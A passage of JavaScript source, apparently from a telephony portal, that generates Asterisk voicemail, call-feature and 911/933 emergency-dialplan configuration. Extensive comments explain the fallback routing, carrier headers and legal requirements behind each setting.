    // message that nothing here plays, and wav49 writes `.WAV` -- an extension
    // the scanner matches case-insensitively and then mislabels.
    'format=wav',
    // Asterisk does not send the mail. See above.
    'attach=no',
    'mailcmd=/bin/true',
    // Compose and forward a message to a colleague from inside the retrieval
    // menu -- "leave a message for another user", and passing one on with a
    // note in front of it.
    //
    // This was off, with a comment saying it was because the portal sends the
    // email. That reasoning was wrong: `attach` is the setting about email,
    // and this one is about a person forwarding a recording to somebody else
    // on the same switch. Turning it off removed a feature nobody had decided
    // to remove.
    'sendvoicemail=yes',
    // Hear the message back, re-record it, before it is left. On every
    // business system anybody has used, and its absence is noticed by the
    // caller rather than by the customer -- you cannot fix the message you
    // fumbled.
    'review=yes',
    // Say the name the mailbox holder recorded rather than reading the
    // extension digits out. `greet.wav` is recorded from the portal (see
    // services/voicemail.js) or from the menu.
    //
    // Not `forcename`: that traps somebody in a recording prompt the first
    // time they check their messages, which is the moment they are least
    // expecting it and most likely to hang up. It is offered, not demanded.
    'forcename=no',
    'forcegreetings=no',
    // Read the caller's number back before the message, and say when it
    // arrived. Both are per-mailbox settings below as well; these are the
    // defaults a mailbox created outside the portal would get.
    'envelope=yes',
    'saycid=no',
    'sayduration=yes',
    'saydurationm=1',
    // A message is not deleted from the spool when it is emailed: the portal
    // is not a delivery guarantee, and the handset's inbox is the customer's.
    'delete=no',
    'maxlogins=3',
    // Silence is what ends a recording when somebody puts the handset down
    // without hanging up. Without it the mailbox records the full maxsecs of
    // nothing and the customer gets a five-minute message of dial tone.
    'maxsilence=5',
    'silencethreshold=128',
    'minsecs=2',
    // A PIN changed on a handset must not be reverted by the next sync.
    'passwordlocation=spooldir',
    // Press 0 to reach a person instead of leaving a message.
    //
    // Safe to turn on globally only because every vm-* context now defines an
    // `o` extension -- see renderVoicemail(). app_voicemail looks for `o` in
    // whatever context the mailbox was reached from, so an account with no
    // operator configured still needs somewhere for the caller to land, and
    // that somewhere apologises and offers the beep again rather than
    // dropping them mid-sentence.
    //
    // No `exitcontext` here on purpose. It is a single global name, and where
    // 0 should go is a fact about one account -- pointing every customer's
    // callers at one context is the opposite of what this setting is for.
    'operator=yes',
    '',
  ];

  // One [zonemessages] entry per distinct timezone in use. The format string
  // is app_voicemail's own default, spelled out rather than inherited: the
  // stock file's `eastern` entry is the only reason a default exists at all,
  // and this file replaces it.
  //
  // Resolved once per stored value, and the same answer is used for the
  // mailbox's own `tz=` below: a mailbox naming a zone with no entry here
  // would read its dates in the switch's own time.
  const zoneByStored = new Map();
  for (const b of boxes) if (!zoneByStored.has(b.timezone)) zoneByStored.set(b.timezone, mailboxZone(b.timezone));
  const zones = new Map();
  for (const tz of zoneByStored.values()) zones.set(zoneName(tz), tz);
  if (!zones.size) zones.set(zoneName('America/New_York'), 'America/New_York');
  L.push('[zonemessages]');
  for (const [name, tz] of [...zones].sort(([a], [b]) => a.localeCompare(b))) {
    L.push(`${name}=${tz}|'vm-received' Q 'digits/at' IMp`);
  }
  L.push('');

  // One context per account, named to match the dialplan. Two accounts may
  // both have a mailbox 1001; the context is what keeps them apart, and it is
  // why VoiceMail() is always generated with `@tenant-<id>`.
  for (const t of tenants) {
    const mine = byTenant.get(t.id) ?? [];
    L.push(`[tenant-${t.id}]  ; ${sanitize(t.name)} (${sanitize(t.slug)})`);
    if (!mine.length) {
      L.push('; no mailboxes on this account', '');
      continue;
    }
    for (const b of mine) {
      // mailbox => password,name,email,pager,options
      //
      // The options are pipe-separated inside the fifth field, which is why
      // they are built as a list and joined rather than written inline: a
      // stray comma in one of them would silently become a sixth field.
      const options = [
        `tz=${zoneName(zoneByStored.get(b.timezone))}`,
        `attach=no`,
        `saycid=${b.say_caller_id ? 'yes' : 'no'}`,
        // Ring the caller back from inside the retrieval menu.
        //
        // Named per account, and the context it names reaches this account's
        // extensions and nothing else -- see renderVmCallback(). The obvious
        // choice, `tenant-<id>`, would have been wrong in a way that costs
        // money: that context carries the outbound patterns, so a callback to
        // the number of whoever last rang would have placed a real PSTN call,
        // billed to the customer, authorised by a four-digit PIN on a mailbox
        // reachable from any phone in the world. Voicemail PINs are the
        // classic toll-fraud way in.
        `callback=vm-callback-${t.id}`,
        // Where pressing 0 is looked up, named per account.
        //
        // Without it app_voicemail looks for an `o` extension in whatever
        // context the caller reached the mailbox from -- and VoiceMail() is
        // generated in seven different places, so "press 0" would work from a
        // line's own mailbox and do nothing from a ring group's fallback, an
        // IVR's, or a DID that drops straight into a general box. Naming one
        // context makes the answer the same wherever the caller came from.
        `exitcontext=vm-operator-${t.id}`,
        // Whether the mailbox copy goes once the portal has emailed it. Named
        // delete_after_email in the portal because that is when it happens.
        `delete=${b.delete_after_email ? 'yes' : 'no'}`,
        `maxmsg=${Math.max(1, Number(b.max_messages) || 100)}`,
        `maxsecs=${Math.max(10, Number(b.max_seconds) || 300)}`,
      ].join('|');
      L.push(
        `${b.mailbox} => ${vmPin(b)},${vmField(b.name) || b.mailbox},,,${options}`,
      );
    }
    L.push('');
  }

  return L.join('\n') + '\n';
}

/**
 * A mailbox PIN, decrypted, and safe to sit in the first field of a mailbox
 * line.
 *
 * app_voicemail wants digits. Anything else here is not a weaker PIN, it is a
 * mailbox that cannot be entered at all -- and a comma would end the field
 * and shift every option along by one. An empty or unusable PIN becomes a
 * refusal to log in rather than a mailbox anyone can open: a letter, which no
 * keypad sends. It was `-`, and that is the one word that does the opposite:
 * app_voicemail reads it as "this mailbox has no PIN" and lets every caller in
 * without asking.
 */
function vmPin(box) {
  const digits = String(decrypt(box.pin) ?? '').replace(/\D/g, '');
  return digits || 'none';
}

/**
 * Text safe to put in one field of a mailbox line.
 *
 * sanitize() is not enough here, and the difference is the comma. A mailbox
 * line is comma-separated, so a mailbox named "Sales, general" -- an entirely
 * reasonable thing to type into the portal -- shifts the email into the name,
 * the pager into the email and the options into the pager. The result is a
 * mailbox with no options and an email address of "general", which
 * app_voicemail loads without complaint.
 *
 * The pipe goes too. It separates the options in the fifth field, and while a
 * pipe in the name is harmless where the name sits today, a field order that
 * ever changes would make it a live problem quietly.
 */
const vmField = (value) => sanitize(value).replace(/[,|=]/g, ' ').replace(/\s+/g, ' ').trim();

/**
 * features.conf -- the DTMF codes people press during a call.
 *
 * One file for the whole switch, not one per account: featuremap is global in
 * Asterisk, and the per-account code in recording_settings is applied as a
 * channel variable in the dialplan instead (see touchSetup). This is the
 * default every account falls back to, and the file without which one-touch
 * recording does nothing at all -- stock Asterisk ships automixmon commented
 * out, so the key press is simply ignored.
 *
 * The accounts using a different code are listed as comments, so an operator
 * looking at this file can see at a glance what is actually in use.
 */
function renderFeaturesUnguarded() {
  const code = platformTouchCode();
  const overrides = db
    .prepare(
      `SELECT t.name, t.slug, s.on_demand_code
         FROM recording_settings s JOIN tenants t ON t.id = s.tenant_id
        WHERE s.on_demand = 'on' AND s.on_demand_code <> ? ORDER BY t.name`,
    )
    .all(code);

  const L = [
    '; ---- generated by the Skyway portal -- do not edit by hand',
    `; ${new Date().toISOString()}`,
    '',
    '[general]',
    '',
    '[featuremap]',
    '; One-touch call recording. A party on the call dials this and a',
    '; MixMonitor starts; dialling it again stops it. Which parties are',
    "; offered it is the Dial()/Queue() x and X options, set per call by the",
    '; generated dialplan -- an outside caller is never given it.',
    `automixmon => ${code}`,
    '',
  ];

  if (overrides.length) {
    L.push('; Accounts using a different code, applied per channel by the dialplan:');
    for (const o of overrides) L.push(`;   ${o.on_demand_code}  ${o.name} (${o.slug})`);
    L.push('');
  }

  // AI receptionists' keypad options. A caller talking to the agent is in
  // Dial's bridge, where only a call feature hears a key; see aiKeyFeatures.
  // Each is enabled only on a caller of that receptionist (DYNAMIC_FEATURES,
  // set in its context), so a 2 pressed anywhere else is just a 2.
  const bots = db
    .prepare(
      `SELECT a.id, a.name, a.options FROM ai_receptionists a JOIN tenants t ON t.id = a.tenant_id
        WHERE a.status = 'active' AND t.status != 'cancelled' ORDER BY a.id`,
    )
    .all();
  const keyed = bots.map((b) => [b, aiKeyFeatures(b)]).filter(([, keys]) => keys.length);
  const pausing = pauseKeys();
  // One section, whichever of the two is there: the switch reads a second one
  // of the same name as more of the first, and a person reading it does not.
  if (keyed.length || pausing.length) L.push('[applicationmap]');
  if (keyed.length) {
    L.push(
      '; AI receptionist keys: the caller presses one while talking to the agent and is',
      '; moved to that option at once; leaving the bridge ends the agent leg.',
    );
    for (const [b, keys] of keyed) {
      L.push(`; ${sanitize(b.name)}`);
      for (const k of keys) {
        L.push(`${k.name} => ${k.digit},self,ChannelRedirect(\${CHANNEL},ai-${Number(b.id)},${k.slug},1)`);
      }
    }
    L.push('');
  }
  if (pausing.length) {
    L.push(
      '; The key that pauses a call recording, one for each account that picked one. Only that',
      "; account's own phones are given it (DYNAMIC_FEATURES), never whoever they are talking to.",
    );
    for (const p of pausing) L.push(`; ${sanitize(p.name)}`, `${PAUSE_FEATURE(p.tenantId)} => ${p.code},self,Gosub(recpause,s,1)`);
    L.push('');
  }
  return L.join('\n') + '\n';
}

/** The switch-wide code. Asterisk's own default for automixmon is *3. */
const platformTouchCode = () => {
  const raw = String(process.env.RECORDING_TOUCH_CODE || '*3').trim();
  return /^[*#0-9]{1,6}$/.test(raw) ? raw : '*3';
};

/**
 * Emergency calling, generated first so it sits above every other pattern in
 * the context and nothing can shadow it.
 *
 * Three things the law asks for, and each is a line here:
 *
 *   911 dials straight through, no 9 in front (Kari's Law). 9911 is mapped
 *   too, because people trained on the old system still dial it -- what is
 *   forbidden is *requiring* the prefix, not accepting it.
 *
 *   The caller's registered location goes out with the call (RAY BAUM'S Act
 *   s.506), as the two ids the carrier issued when the address was
 *   registered -- see "what the carrier is sent" below for which of the lines
 *   here actually reach it.
 *
 *   Someone on site is told it happened (Kari's Law again), so a human can
 *   unlock the door and meet the responders.
 *
 * A line whose holder has no dispatchable address is still dialled -- refusing
 * to place a 911 call would be far worse than placing one with thin location
 * data -- but it is tagged so the carrier and the logs both show the gap.
 *
 * TWO ROADS, AND A REPORT WHEN NEITHER CONNECTS
 *
 * The entry used to end `Dial(PJSIP/911@telnyx-emergency,,e)`, `Hangup()`,
 * and nothing else. That endpoint is defined only in a file an operator
 * copies in by hand (deploy/asterisk/pjsip-emergency.conf), the deployment
 * guide never mentioned it, and on the first production server it was not
 * there. Dial() at an endpoint the switch does not have creates no channel
 * and sends nothing: the phone was answered 404 by the switch itself, at
 * once, on every 911 and 933 call -- while the portal, which had been told
 * the call was being placed, recorded the on-site notice as sent. Nothing
 * anywhere said the call had failed.
 *
 * Everything added for that sits AFTER that Dial, on lines Asterisk only
 * reaches when it did not connect: Dial() ends the dialplan when an answered
 * call is hung up, and when the caller gives up while it rings. Nothing
 * before the Dial has changed, and the Dial itself has not -- so a switch
 * whose operator did install a working emergency endpoint places the call
 * exactly as it always has.
 *
 *   The second road is the account's own carrier trunk, the endpoint its
 *   ordinary outside calls leave by (outboundTrunkFor). The carrier does not
 *   ask for a connection of its own for emergency calls -- it says to test
 *   933 on the one ordinary calls use -- and the sync already writes that
 *   endpoint, so this needs no file anybody edits. The number is dialled as
 *   the bare digits, never through [outbound]: the normalising there is one
 *   edit away from sending +1911, which the carrier refuses.
 *
 *   It is tried when the first attempt ended CHANUNAVAIL or CONGESTION. Those
 *   two are every way an attempt can fail to reach the carrier at all -- no
 *   such endpoint, no contact answering, no reply, a network or DNS fault --
 *   and also a carrier that turned the call away at the door, which is worth
 *   the second road as well: the usual reason is the first endpoint's own
 *   credentials. A failed attempt leaves no call behind (each of these is a
 *   final refusal or no INVITE at all), so a second cannot become a second
 *   call to the dispatcher. BUSY and NOANSWER mean the carrier took the call,
 *   and are not retried.
 *
 *   An account with no trunk of its own has no second road, and its entry is
 *   the one it always had with the report added. A platform-wide trunk is not
 *   borrowed for it: nothing else lets one account's calls leave by another
 *   owner's carrier connection, and 911 is not the place to start guessing.
 *
 *   The emergency endpoint is never generated. A second PJSIP object with a
 *   name the switch already has makes res_pjsip refuse the whole
 *   configuration, so writing [telnyx-emergency] on a switch where somebody
 *   has installed, or later installs, the hand-made file would take every
 *   phone down with it.
 *
 *   A last resort, on the trunk again. A phone with a registered address
 *   presents the carrier's id for that address, in a form taken from the
 *   carrier's written example and proved by nothing yet. If the carrier
 *   answers that with a refusal, the call is offered once more by the same
 *   trunk as the phone's callback number (emergencyCallback), with no location
 *   id -- which is what an unregistered phone on the same account presents,
 *   and what the carrier documents connecting (to a national centre that has
 *   to ask where the caller is, and at a charge). Without it, registering a
 *   phone could be what stops its 911 call while the unregistered phone
 *   beside it gets through. See afterEmergencyDial for when, and for how the
 *   portal is told that it happened whether or not the call then connects.
 *
 * WHAT THE CARRIER IS SENT
 *
 * On the first attempt, by telnyx-emergency, the caller id is the id the
 * carrier issued for this phone's registered address (sip_from_id), and that
 * endpoint builds From and P-Asserted-Identity from it (send_pai) -- as it
 * always has, because nothing ahead of the first Dial is changed.
 *
 * On the trunk attempt a registered phone sends what the carrier's dynamic
 * E911 documentation asks for: the callback number the carrier holds for it
 * in From, sip_from_id in P-Asserted-Identity, and its address id in
 * Geolocation. The trunk endpoint cannot make From and P-Asserted-Identity
 * differ, so that attempt is placed through a companion of the trunk -- the
 * same carrier connection with send_pai off (renderE911Companion) -- and the
 * identity header is added on the carrier's leg by the pre-dial handler. Sent
 * with sip_from_id in both, as it was before, the first production server's
 * two 933 tests from registered phones were refused. A phone with no
 * registered address presents its callback number by the trunk, as before.
 *
 * The presentation is set to allowed first: the trunk has no
 * trust_id_outbound, and would send "Anonymous" and no P-Asserted-Identity
 * for a caller marked private.
 *
 * The PJSIP_HEADER lines before the Dial do not reach the carrier, whatever
 * they look like. They act on the channel they run on -- the phone's -- and
 * the carrier's leg is a different one, made later by Dial(). They are left
 * exactly as they were because nothing ahead of the first Dial is touched
 * here; they are not what delivers the location and never were.
 *
 * What does is the pre-dial handler on the trunk attempt (renderEmergencyOutbound):
 * it runs on the carrier's own leg before the INVITE is built and adds the
 * Geolocation header there, and on the companion's leg P-Asserted-Identity,
 * in the form the carrier's documentation shows. Until a 933 call has read
 * the right address back, that form is the carrier's written example and
 * nothing more.
 */
function renderEmergency(tenant) {
  // Where emergency calls terminate. Telnyx's documented target for dynamic
  // E911; overridable because the sandbox and some regions differ.
  const trunkHost = process.env.E911_TRUNK_HOST || 'sip.telnyx.com';
  const L = [
    '; ================= emergency calling =================',
    "; 911 dials through with no prefix (Kari's Law, 47 CFR 9.16).",
    "; Caller location attached per device (RAY BAUM'S Act s.506, 47 CFR 9.8).",
    '',
    'exten => 911,1,NoOp(EMERGENCY CALL from ${CHANNEL(endpoint)})',
    // Keyed by the *device* that placed the call, not by the extension it
    // rings as. A desk phone at the office and a softphone at home share a
    // number but are in different buildings, so the number cannot answer
    // "where is this caller".
    //
    // The location cannot be looked up from the dialplan, so it is compiled
    // into a companion context. One entry point, one lookup -- rather than an
    // exten per device, which would collide because the extension is keyed by
    // the digits dialled, not by who dials.
    ` same => n,Gosub(e911-loc-${tenant.id},\${CHANNEL(endpoint)},1)`,
    ' same => n,Set(CALLERID(name)=${E911_NAME})',
    // Telnyx dynamic E911: the endpoint we pre-registered for this device is
    // identified by sip_from_id in the From/PAI, and its location by
    // sip_geolocation_id in the Geolocation header. Telnyx resolves both to
    // the address on file and routes to the right PSAP.
    ' same => n,Set(CALLERID(num)=${E911_FROM_ID})',
    ` same => n,Set(PJSIP_HEADER(add,P-Asserted-Identity)=<sip:\${E911_FROM_ID}@${trunkHost}>)`,
    // Only when there is one: an empty Geolocation header is a malformed
    // header on the one call that must not be refused.
    ' same => n,ExecIf($["${E911_GEO_ID}" != ""]?Set(PJSIP_HEADER(add,Geolocation)=<${E911_GEO_ID}>))',
    ' same => n,ExecIf($["${E911_GEO_ID}" != ""]?Set(PJSIP_HEADER(add,Geolocation-Routing)=yes))',
    // A device we never registered has no ids to send. The call still goes --
    // never block 911 -- but it goes as an unregistered caller, which the
    // carrier treats as a location-unknown call rather than silently sending
    // somebody else's address.
    ' same => n,ExecIf($["${E911_FROM_ID}"=""]?NoOp(WARNING unregistered device placing 911 call))',
  ];

  const notify = notifyTarget(tenant.emergency_notify);
  L.push(...onSiteNotice(tenant, '911', notify));
  if (!notify && tenant.emergency_notify) {
    L.push(` same => n,NoOp(WARNING the on-site alert target is not an email address or an extension -- no alert sent)`);
  }

  L.push(
    // The endpoint an operator may have installed by hand, tried first and
    // exactly as before. Where there is none this creates no channel and
    // returns at once, and the lines after it are the call's real road.
    ` same => n,Dial(PJSIP/911@${EMERGENCY_ENDPOINT},,e)`,
    ...afterEmergencyDial(tenant, '911'),
    ' same => n,Hangup()',
    '',
    // 933 is the carrier's echo test: it reads back the number and the
    // address on file, which is the only safe way to check a location.
    // Never test with 911.
    'exten => 933,1,NoOp(E911 echo test from ${CHANNEL(endpoint)})',
    ` same => n,Gosub(e911-loc-${tenant.id},\${CHANNEL(endpoint)},1)`,
    ' same => n,Set(CALLERID(num)=${E911_FROM_ID})',
    ` same => n,Set(PJSIP_HEADER(add,P-Asserted-Identity)=<sip:\${E911_FROM_ID}@${trunkHost}>)`,
    // Only when there is one, as on 911. A phone with no registered location
    // has no id, and an unconditional add sent `Geolocation: <>` -- a header
    // the carrier may refuse the whole call over -- so the test failed for a
    // reason the real 911 call from the same phone does not have, and said
    // nothing true about the road it is there to prove.
    ' same => n,ExecIf($["${E911_GEO_ID}" != ""]?Set(PJSIP_HEADER(add,Geolocation)=<${E911_GEO_ID}>))',
    // The same notice a 911 call sends, marked as a test all the way down, so
    // an administrator can prove somebody on site is told without placing an
    // emergency call to find out.
    ...onSiteNotice(tenant, '933', notify),
    ` same => n,Dial(PJSIP/933@${EMERGENCY_ENDPOINT},,e)`,
    ...afterEmergencyDial(tenant, '933'),
    ' same => n,Hangup()',
    '',
    // Not required, and accepted anyway: people trained on the old system
    // still dial 9 first. What the law forbids is *requiring* the prefix.
    'exten => 9911,1,Goto(911,1)',
    '',
  );

  if (!tenant.emergency_notify) {
    L.push(
      '; WARNING: no on-site notification address is set for this account.',
      "; Kari's Law requires someone on site to be alerted when 911 is dialled.",
      '',
    );
  }
  return L;
}

/** The context whose one job is the carrier's leg of an emergency call placed by the account's trunk. */
const E911_OUT = (tenantId) => `e911-out-${Number(tenantId)}`;

/**
 * The endpoints an account's 911 and 933 entries dial, in the order they are
 * dialled. Exported, and used to write the entries, so that what the doctor
 * and the sync ask the switch about is what the dialplan really names.
 */
export function emergencyRoutes(tenantId) {
  const trunk = emergencyTrunk(tenantId);
  return trunk ? [EMERGENCY_ENDPOINT, companionOf(trunkId(trunk)), trunkId(trunk)] : [EMERGENCY_ENDPOINT];
}

/**
 * The account's own trunk, which its 911 and 933 calls are offered to after
 * the emergency endpoint -- the one its ordinary calls leave by -- or null.
 * Never a platform trunk: see renderEmergency.
 */
function emergencyTrunk(tenantId) {
  return outboundTrunkFor(tenantId);
}

/**
 * The host the identity header names on a call through the account's trunk:
 * the trunk's own, which is also the From header's (from_domain). Taken
 * through sanitize() like everything else written into the dialplan, and then
 * down to what a host name can hold, since it sits inside an ExecIf().
 */
function e911Host(trunk) {
  return sanitize(trunk?.host).replace(/[^A-Za-z0-9.-]/g, '') || process.env.E911_TRUNK_HOST || 'sip.telnyx.com';
}

/**
 * Every account that could place a 911 call today -- it has a phone in
 * service -- with the endpoints that call would be offered to. For the doctor
 * and the sync (lib/emergency-route.js decides what the switch's answer
 * means). Cancelled accounts have no dialplan and are left out.
 */
export function emergencyRouteAccounts() {
  return db
    .prepare(
      `SELECT t.id, t.name,
              (SELECT count(*) FROM devices d
                WHERE d.tenant_id = t.id AND d.status IN ('active', 'emergency_only') AND d.kind != 'test_phone') AS phones
         FROM tenants t
        WHERE t.status != 'cancelled'
        ORDER BY t.id`,
    )
    .all()
    .filter((t) => t.phones > 0)
    .map((t) => ({ ...t, routes: emergencyRoutes(t.id) }));
}

/**
 * Everything between an emergency Dial that did not connect and the Hangup.
 *
 * Reached only then -- see renderEmergency. For an account with a trunk of
 * its own that is the second attempt and what it needs, and after it the
 * last resort (asUnregistered); for every account it ends with the report.
 *
 * The second attempt is one of two Dials, and never both: a registered phone
 * with a number to present goes by the trunk's companion, in the form the
 * carrier documents; every other phone goes by the trunk itself, exactly as
 * before. A registered phone whose companion attempt never left the switch
 * (cause 3) is then sent by the trunk too, as it was before the companion
 * existed, so a companion that did not load takes nothing away. Each is
 * decided into one variable first (E911_AS_FILED, E911_BY_TRUNK), and the
 * lines that act on it test that variable alone.
 *
 * The lines ahead of each Dial are all Set(), or Set() under ExecIf(), which
 * return success whatever they are given, so none of them can end the call:
 *
 *   The first attempt's result is kept, because DIALSTATUS and HANGUPCAUSE
 *   are about to be overwritten by the second and the report wants both --
 *   "no such endpoint, then the carrier said 404" is two different faults.
 *
 *   The location id is copied to a variable the carrier's leg inherits (two
 *   underscores), and for the companion the phone's sip_from_id too. The
 *   pre-dial handler runs on that leg, where the phone's own variables do
 *   not exist. They are handed over this way and not written into the Dial:
 *   an option string with a stray parenthesis in it makes Dial() refuse to
 *   dial at all, so the b() below is a constant. The id is cleared again
 *   before any Dial by the trunk itself, which builds its own identity
 *   header (send_pai).
 *
 *   The presentation is set to allowed -- see "what the carrier is sent".
 */
function afterEmergencyDial(tenant, kind) {
  const first = EMERGENCY_ENDPOINT;
  const trunk = emergencyTrunk(tenant.id);
  const second = trunk ? trunkId(trunk) : undefined;
  const L = [];
  if (second) {
    const companion = companionOf(second);
    const handler = `b(${E911_OUT(tenant.id)}^s^1)`;
    const filed = '$["${E911_AS_FILED}" = "1"]?';
    const plainTrunk = '$["${E911_BY_TRUNK}" = "1"]?';
    L.push(
      ` same => n,NoOp(${kind} by ${first} did not connect -- \${DIALSTATUS} cause \${HANGUPCAUSE})`,
      ' same => n,Set(E911_FIRST_STATUS=${DIALSTATUS})',
      ' same => n,Set(E911_FIRST_CAUSE=${HANGUPCAUSE})',
      ' same => n,Set(__E911_SEND_GEO=${E911_GEO_ID})',
      ' same => n,Set(CALLERID(pres)=allowed_not_screened)',
      // Whether the trunk is tried at all, decided once from the first
      // attempt -- the condition the trunk attempt has always had.
      ' same => n,Set(E911_TRY=${IF($["${DIALSTATUS}" = "CHANUNAVAIL" | "${DIALSTATUS}" = "CONGESTION"]?1:0)})',
      // A registered phone with a number to present: the form the carrier
      // documents, through the companion endpoint (renderE911Companion). The
      // callback number the carrier holds for the phone as the caller id,
      // which that endpoint sends in From alone, and its id handed to the
      // carrier's leg for the pre-dial handler to put in P-Asserted-Identity.
      // E911_FROM_NUM is written only for a registered phone on an account
      // with a trunk, and only as a telephone number.
      ' same => n,Set(E911_AS_FILED=${IF($["${E911_TRY}" = "1" & "${E911_FROM_NUM}" != ""]?1:0)})',
      ` same => n,ExecIf(${filed}Set(CALLERID(num)=\${E911_FROM_NUM}))`,
      ` same => n,ExecIf(${filed}Set(__E911_SEND_PAI=\${E911_FROM_ID}))`,
      // No time limit, as on the first attempt: nothing here should end the
      // call but the two people on it. ExecIf() hands back what Dial()
      // returns, so an answered call ends the dialplan here as it would there.
      ` same => n,ExecIf(${filed}Dial(PJSIP/${kind}@${companion},,${handler}))`,
      // The trunk itself, exactly as it was dialled before the companion
      // existed: for every phone that is not registered, and for a registered
      // one whose companion attempt never left the switch (cause 3 -- the
      // companion is not loaded, or the carrier is not answering the
      // connection). So a companion that failed to load costs a registered
      // phone nothing it had before; the doctor and the sync say it is
      // missing.
      ' same => n,Set(E911_BY_TRUNK=${IF($["${E911_TRY}" = "1" & "${E911_AS_FILED}" != "1"]?1:0)})',
      ' same => n,ExecIf($["${E911_AS_FILED}" = "1" & "${DIALSTATUS}" = "CHANUNAVAIL" & "${HANGUPCAUSE}" = "3"]?Set(E911_BY_TRUNK=1))',
      ` same => n,ExecIf(${plainTrunk}Set(CALLERID(num)=\${E911_FROM_ID}))`,
      ` same => n,ExecIf(${plainTrunk}Set(__E911_SEND_PAI=))`,
      ` same => n,ExecIf(${plainTrunk}Dial(PJSIP/${kind}@${second},,${handler}))`,
      ...asUnregistered(tenant, kind, second),
    );
  }
  L.push(...emergencyCallFailed(tenant, kind, { first, second }));
  return L;
}

/** The event the portal is told by that a call was refused as registered and is being offered again. */
const EMERGENCY_RETRIED_EVENT = 'EmergencyCallRetried';

/**
 * The last resort: the account's trunk once more, as an unregistered caller.
 *
 * Reached only after the trunk attempt, and so only when nothing has
 * connected. What a registered phone presents on that attempt -- its
 * callback number in From, the carrier's id for it in P-Asserted-Identity,
 * and the location id in a header (or, where its companion did not load, the
 * carrier's id as the caller id, as before) -- is the carrier's written
 * example and has been proved by nothing.
 * If the carrier turns that down, the report used to be the next line: the
 * registered phone's call failed, while an unregistered phone on the same
 * account, which presents a plain number, would have been connected.
 *
 * So the call is offered again by the same trunk as that plain number --
 * E911_CALLBACK, the number a dispatcher would ring this phone back on,
 * written into the location table beside the ids -- and with the location id
 * cleared, and the phone's id with it, so the pre-dial handler adds no
 * header. The carrier documents
 * connecting such a call as an unregistered caller. That is a worse call
 * than a registered one (a national centre answers and has to ask where the
 * caller is, and the carrier charges for it) and a far better one than none.
 *
 * When. E911_PLAIN is worked out once, on one line, from what the trunk
 * attempt ended with:
 *
 *   CHANUNAVAIL  the carrier gave the call a final refusal, so there is no
 *                call anywhere for this one to double. It is also what the
 *                status still reads only if the trunk was tried: the trunk is
 *                tried after CHANUNAVAIL or CONGESTION and after nothing
 *                else, so a first attempt that ended any other way leaves a
 *                status that is not this one.
 *   not cause 3  the trunk is not on the switch or its carrier is not
 *                answering: nothing was sent, and nothing was refused.
 *   not cause 18 the carrier never replied. Asking again would hold a caller
 *                who has already waited half a minute for another half, and
 *                what was presented cannot be what was wrong.
 *   a number     a phone with no registered address has no E911_CALLBACK: it
 *                presented its plain number on the attempt before, and the
 *                same call again would get the same answer. Nor has an
 *                account that holds no number.
 *
 * Every line between the two Dials is a Set(), a Log() or a UserEvent(),
 * none of which can end a call, and each of the conditional ones tests the
 * one variable -- so either all of them run or none does. The Dial's option
 * string is the same constant as the attempt before.
 *
 * The portal is told before the Dial and not after it, because after it there
 * may be no line to tell it from: a call that connects ends the dialplan
 * here. What it records is that the call was refused as registered and
 * offered again (recordEmergencyCallRetry), which stays on the row if nothing
 * more is heard, and is replaced by the failure if this attempt fails too.
 * Every value on the event is filtered as emergencyCallFailed filters its
 * own.
 *
 * The trunk attempt's result is kept under its own name for the report that
 * follows a last attempt that fails too, since DIALSTATUS and HANGUPCAUSE are
 * about to be overwritten once more. Kept only when that attempt is made, so
 * the report of a call that was never offered a third time has nothing there.
 */
function asUnregistered(tenant, kind, trunk) {
  const id = Number(tenant.id);
  const when = '$["${E911_PLAIN}" = "1"]';
  return [
    ' same => n,Set(E911_PLAIN=${IF($["${DIALSTATUS}" = "CHANUNAVAIL" & "${HANGUPCAUSE}" != "3" & ' +
      '"${HANGUPCAUSE}" != "18" & "${E911_CALLBACK}" != ""]?1:0)})',
    ` same => n,ExecIf(${when}?Set(E911_TRUNK_STATUS=\${DIALSTATUS}))`,
    ` same => n,ExecIf(${when}?Set(E911_TRUNK_CAUSE=\${HANGUPCAUSE}))`,
    ` same => n,ExecIf(${when}?Log(WARNING,Skyway: tenant-${id} ${kind} from \${CHANNEL(endpoint)} was refused by the carrier ` +
      `as registered -- \${DIALSTATUS} cause \${HANGUPCAUSE} -- offering it again by ${trunk} as an unregistered caller))`,
    ` same => n,ExecIf(${when}?UserEvent(${EMERGENCY_RETRIED_EVENT},ETenant: ${id},EKind: ${kind},` +
      `EId: ${eventArg('UNIQUEID')},EStatus: ${eventArg('DIALSTATUS')},ECause: ${eventArg('HANGUPCAUSE')},` +
      `EBy: ${trunk},EEndpoint: ${eventArg('CHANNEL(endpoint)')},EDevice: \${FILTER(0-9,\${E911_DEVICE})}))`,
    ` same => n,ExecIf(${when}?Set(CALLERID(num)=\${E911_CALLBACK}))`,
    ` same => n,ExecIf(${when}?Set(__E911_SEND_GEO=))`,
    // And no identity header by hand: the trunk builds its own from the
    // caller id (send_pai), and the companion attempt may have left the id
    // here for its own leg.
    ` same => n,ExecIf(${when}?Set(__E911_SEND_PAI=))`,
    ` same => n,ExecIf(${when}?Dial(PJSIP/${kind}@${trunk},,b(${E911_OUT(id)}^s^1)))`,
  ];
}

/** The event the portal is told a failed 911 or 933 call by. Handled in #emergencyCallFailed. */
const EMERGENCY_FAILED_EVENT = 'EmergencyCallFailed';

/**
 * Saying so when 911, or a 933 test, connected by no road.
 *
 * The same two lines 988 and 711 end with (serviceCallFailed), for the same
 * reason and with more at stake: an error in the switch's own log, and an
 * event for the portal, which writes it on the call's row and emails the
 * operator -- see recordEmergencyCallFailure in services/emergency-notice.js.
 * Both run after the last attempt and only when nothing connected, so
 * neither can delay or prevent a call.
 *
 * EStatus and ECause are the last attempt's. On an account with two roads
 * that is the trunk's when the trunk was tried, and EFirstStatus and
 * EFirstCause are the emergency endpoint's; with the cause they tell a road
 * that does not exist on the switch (3) from a carrier that answered and
 * refused (1 for a 404, 21 for a 401 or 403). EBy and EFirst are the endpoint
 * names, fixed when the file is written.
 *
 * On an account with two roads the trunk may have been tried twice (see
 * asUnregistered). EPlain is 1 when it was, and then EStatus and ECause are
 * that last attempt's -- the call as an unregistered caller -- and
 * ETrunkStatus and ETrunkCause are what the trunk answered to the call as
 * registered. When it was not, EPlain is 0 and the other two are empty.
 *
 * Every call-time value goes through FILTER(), exactly as on the event that
 * announced the call (onSiteNotice): UserEvent() separates its fields with
 * commas and names them with a colon, and a value with either in it would
 * start a field of its own. EId and EDevice are what the portal finds the
 * call's row by, and are filtered the way that event filters them so the two
 * arrive the same.
 */
function emergencyCallFailed(tenant, kind, { first, second }) {
  const id = Number(tenant.id);
  const earlier = second
